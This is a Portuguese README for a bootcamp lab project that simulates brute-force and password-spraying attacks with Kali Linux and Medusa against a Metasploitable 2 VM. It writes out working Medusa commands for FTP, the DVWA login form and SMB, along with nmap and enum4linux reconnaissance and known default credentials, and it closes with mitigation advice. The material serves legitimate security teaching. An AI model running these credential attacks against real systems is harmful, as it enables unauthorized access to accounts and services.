# 🛡️ Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio do **Bootcamp Santander Cibersegurança - Do Zero à Prática** na [DIO (Digital Innovation One)](https://www.dio.me/).

> [!WARNING]
> **Aviso Legal e Ético:** Todo o conteúdo, scripts e comandos documentados neste repositório foram executados exclusivamente em um **ambiente de laboratório isolado e controlado** (máquinas virtuais locais em rede *Host-Only*), com fins estritamente educacionais. Nunca utilize essas técnicas em sistemas sem autorização explícita.

---

## 🎯 Objetivos do Desafio

- Compreender o funcionamento de ataques de força bruta e *password spraying* em diferentes serviços (**FTP**, **Web/DVWA** e **SMB**).
- Configurar um laboratório seguro utilizando **VirtualBox** com **Kali Linux** (atacante) e **Metasploitable 2** (alvo vulnerável).
- Utilizar a ferramenta **Medusa** para auditoria de credenciais em ambiente controlado.
- Documentar wordlists, comandos, validação de acessos e **medidas de mitigação**.

---

## 🖥️ Arquitetura do Ambiente (VirtualBox)

As duas máquinas virtuais foram configuradas no **VirtualBox** utilizando uma rede interna isolada (**Host-Only Adapter**), garantindo que nenhum tráfego seja enviado para a internet ou rede externa:

| Máquina Virtual | Função | Sistema / Aplicação | IP de Exemplo (Host-Only) |
| :--- | :--- | :--- | :--- |
| **Kali Linux** | Atacante / Auditor | Medusa, Nmap, Enum4linux, Curl | `192.168.56.100` |
| **Metasploitable 2** | Alvo Vulnerável | vsftpd (FTP), DVWA (HTTP), Samba (SMB) | `192.168.56.101` |

---

## 🔍 Reconhecimento Inicial

Antes de iniciar os testes de credenciais, foi realizada a enumeração de portas e serviços ativos no alvo com o **Nmap**:

```bash
nmap -sV -sC -p 21,80,139,445 192.168.56.101
```

- **Porta 21 (FTP):** `vsftpd 2.3.4`
- **Porta 80 (HTTP):** Apache com **DVWA** (*Damn Vulnerable Web Application*)
- **Portas 139 / 445 (SMB):** Samba (`netbios-ssn` / `microsoft-ds`)

---

## ⚔️ Cenários de Ataque Simulados

As wordlists utilizadas nos testes estão disponíveis na pasta [`/wordlists`](./wordlists):
- [`wordlists/users.txt`](./wordlists/users.txt)
- [`wordlists/passwords.txt`](./wordlists/passwords.txt)

Os scripts prontos para execução estão na pasta [`/scripts`](./scripts).

---

### 1. Força Bruta em FTP (`medusa -M ftp`)

O protocolo FTP transmite credenciais em texto claro e, sem proteção contra tentativas repetidas, permite testar combinações de usuário e senha rapidamente.

**Comando utilizado:**
```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

- `-h`: IP do alvo
- `-U` / `-P`: Wordlists de usuários e senhas
- `-M ftp`: Módulo FTP do Medusa
- `-t 4`: 4 threads simultâneas
- `-f`: Para ao encontrar a primeira credencial válida

**Validação de acesso:**
Após o Medusa identificar a credencial válida (ex.: `msfadmin:msfadmin` ou `service:service`), o acesso é confirmado conectando diretamente ao serviço:
```bash
ftp 192.168.56.101
```

---

### 2. Automação em Formulário Web — DVWA (`medusa -M web-form`)

O **DVWA** possui um formulário de login HTTP (`POST`) em `/dvwa/login.php`. Quando o login falha, a aplicação retorna a mensagem `"Login failed"`.

**Comando utilizado:**
```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -t 4 -f
```

- `FORM`: Caminho do formulário de login
- `DENY-SIGNAL`: Texto presente na resposta quando a autenticação falha
- `FORM-DATA`: Estrutura dos parâmetros enviados no `POST`

**Validação de acesso:**
Com a credencial encontrada (ex.: `admin:password`), é possível autenticar-se diretamente no navegador em `http://192.168.56.101/dvwa/login.php`.

---

### 3. Password Spraying em SMB com Enumeração de Usuários (`medusa -M smbnt`)

Diferente da força bruta tradicional (muitas senhas para um usuário), o **Password Spraying** testa **uma única senha comum** contra **vários usuários**, reduzindo o risco de bloqueio de contas (*account lockout*).

**Passo 1 — Enumeração de usuários SMB:**
```bash
enum4linux -U 192.168.56.101 | grep -E "user:\[|Account:"
```

**Passo 2 — Password Spraying com Medusa:**
```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -p msfadmin -M smbnt -t 4
```

- `-p msfadmin`: Testa apenas uma senha contra toda a lista de usuários
- `-M smbnt`: Módulo SMB do Medusa

**Validação de acesso:**
```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Medidas de Mitigação e Prevenção

Para proteger ambientes reais contra ataques de força bruta e *password spraying*, recomenda-se:

1. **Bloqueio Temporário e Rate Limiting:**
   - Implementar bloqueio progressivo após *N* tentativas falhas (ex.: **Fail2ban** para SSH/FTP/HTTP).
   - Aplicar *rate limiting* e **CAPTCHA** em formulários de login web.
2. **Política de Senhas Fortes:**
   - Exigir senhas longas, complexas e únicas, evitando senhas padrão (`admin`, `123456`, `msfadmin`).
3. **Autenticação Multifator (MFA):**
   - Exigir um segundo fator de autenticação, tornando senhas vazadas ou descobertas insuficientes para o acesso.
4. **Desativação de Serviços Legados e Inseguros:**
   - Substituir **FTP** por **SFTP** ou **FTPS** (com tráfego criptografado).
   - Restringir o acesso ao **SMB** apenas à rede interna confiável via firewall e desabilitar versões antigas (SMBv1).
5. **Monitoramento e Alertas:**
   - Centralizar logs de autenticação (SIEM) para detectar picos de falhas de login (`Event ID 4625` no Windows, `/var/log/auth.log` no Linux).

---

## 📁 Estrutura do Repositório

```text
dio-brute-force-medusa/
├── README.md
├── images/
│   └── README.md          # Guia para adicionar capturas de tela do laboratório
├── scripts/
│   ├── recon.sh           # Varredura Nmap e enumeração SMB
│   ├── ataque_ftp.sh      # Script de força bruta FTP
│   ├── ataque_dvwa.sh     # Script de força bruta no formulário DVWA
│   └── ataque_smb.sh      # Script de password spraying SMB
└── wordlists/
    ├── users.txt          # Lista simples de usuários para teste
    └── passwords.txt      # Lista simples de senhas para teste
```

---

## 📚 Referências

- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [Medusa — Parallel Network Login Auditor](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
